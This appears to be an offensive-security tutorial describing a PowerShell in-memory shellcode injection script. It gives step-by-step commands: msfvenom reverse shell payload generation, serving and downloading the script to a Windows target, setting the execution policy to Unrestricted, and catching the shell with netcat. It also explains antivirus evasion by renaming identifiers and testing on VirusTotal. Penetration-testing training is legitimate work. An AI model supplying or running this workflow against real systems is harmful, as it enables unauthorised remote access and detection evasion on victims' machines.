This script demonstrates a fundamental template for performing in-memory code injection. It begins by importing essential Windows API functions: VirtualAlloc to allocate memory, CreateThread from kernel32.dll to create a new execution thread, and memset from msvcrt.dll (Microsoft Visual C Runtime) to write data to memory. These functions collectively enable the allocation of memory, writing of arbitrary data into the allocated space, and execution of that code in a separate thread.

The core logic of the script involves allocating a memory block using VirtualAlloc, then iterating over the payload stored in the byte array $var1 to write each byte into this allocated memory using memset. Finally, the injected payload residing in memory is executed within a new thread via the CreateThread API.

To generate the payload, one can use msfvenom. For example, for a 32-bit system, the following command generates a reverse shell payload:

text
msfvenom -p windows/shell_reverse_tcp LHOST=YOURIP LPORT=443 -f powershell -v sc
For a 64-bit system, the command is similar but uses the x64 payload, and requires changing $x.ToInt32 to $x.ToInt64 for proper 64-bit execution:

text
msfvenom -p windows/x64/shell_reverse_tcp LHOST=YOURIP LPORT=443 -f powershell -v sc
The output payload, which typically begins with byte sequences like 0xfc through 0xdf, should be copied and assigned to the $sc variable in the script.

To transfer the bypass.ps1 PowerShell script to the target machine, run an HTTP server on Kali Linux:

text
python3 -m http.server 8080
On the Windows target machine, download the script using PowerShell:

text
powershell.exe (New-Object System.Net.WebClient).DownloadFile('http://IP:port/bypass.ps1', 'bypass.ps1')
Next, set the PowerShell execution policy to unrestricted to allow script execution:

text
Set-ExecutionPolicy -ExecutionPolicy Unrestricted
Then execute the script:

text
.\bypass.ps1
Meanwhile, on Kali, listen for an incoming reverse shell connection via netcat:

text
rlwrap nc -nvlp 443
The reverse shell connection will be established once the script runs successfully on the Windows machine.

It is important to note that scripts, being interpreted text files, are less likely to be fingerprinted compared to compiled binaries, which have more rigid and recognizable data structures. Anti-virus (AV) vendors often rely on static signature detection based on identifiable strings such as variable and function names. To evade such detections, one can rename variables and functions in the script — for example, replacing win32 functions with uwin32, renaming the $winFunc variable to $var2, and the $sc variable to $var1.

After modifying the script, it is recommended to check its detection rate on services like VirusTotal (https://www.virustotal.com). Typically, such obfuscation can result in the script being undetected by approximately 60% of antivirus engines.
